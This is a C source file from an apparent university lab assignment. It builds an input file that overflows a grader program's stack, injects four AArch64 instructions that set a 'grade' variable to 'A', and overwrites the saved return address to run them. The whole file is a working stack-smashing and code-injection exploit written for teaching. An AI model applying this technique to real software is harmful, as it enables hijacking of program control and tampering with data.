/*--------------------------------------------------------------------*/
/* createdataA.c                                                      */
/* Authors: Vikram Kakaria, Saurish Srivastava                        */
/*--------------------------------------------------------------------*/

/* Produces a file called dataA with the student name (Vikram/Saurish),
   a nullbyte, padding to overflow the stack, four injected instructions
   that overwrite 'grade' with 'A', and the address of our injected code
   to affect getName's saved x30. */

#include <stdlib.h>
#include <stdio.h>
#include "miniassembler.h"

/* The main function writes all the bytes for the exploit into
   dataA. It takes no arguments, reads no input, writes only
   to the file "dataA", and returns EXIT_SUCCESS on success,
   or EXIT_FAILURE if the file cannot be opened. */
int main(void)
{
    unsigned int uiMovInstr;
    unsigned int uiAdrInstr;
    unsigned int uiStrbInstr;
    unsigned int uiBranchInstr;
    unsigned long ulReturnAddr;

    /* Create file named "dataA" in "w" mode */
    FILE *file = fopen("dataA", "w");

    /* If file cannot be opened/NULL return EXIT_FAILURE */
    if (file == NULL)
        return EXIT_FAILURE;

    /* 14-byte name + nullbyte */
    fprintf(file, "Vikram/Saurish");
    fprintf(file, "%c", '\0');

    /* 17 bytes of padding to reach file-offset 32 (15+17) */
    fprintf(file, "VSVSVSVSVSVSVSVSV");

    /* Inject “mov w0, #'A' — register w0 w/ the ASCII 'A' */
    uiMovInstr = MiniAssembler_mov(0, 'A');
    fwrite(&uiMovInstr, sizeof(uiMovInstr), 1, file);

    /* adr x1, &grade (loads address of grade byte into x1 (at bss address 0x420044) */
    uiAdrInstr = MiniAssembler_adr(1, 0x420044, 0x42007c);
    fwrite(&uiAdrInstr, sizeof(uiAdrInstr), 1, file);

    /* strb w0, [x1] (stores byte in w0 ('A') into memory pointed to by x1) -> overwrites */
    uiStrbInstr = MiniAssembler_strb(0, 1);
    fwrite(&uiStrbInstr, sizeof(uiStrbInstr), 1, file);

    /* b 0x40089c (branch back to grader's main code) */
    uiBranchInstr = MiniAssembler_b(0x40089c, 0x420084);
    fwrite(&uiBranchInstr, sizeof(uiBranchInstr), 1, file);

    /* overwrite getName's saved x30 with the address of our injected code */
    ulReturnAddr = 0x420078;
    fwrite(&ulReturnAddr, sizeof(ulReturnAddr), 1, file);

    /* Close and return success */
    fclose(file);
    return EXIT_SUCCESS;
}
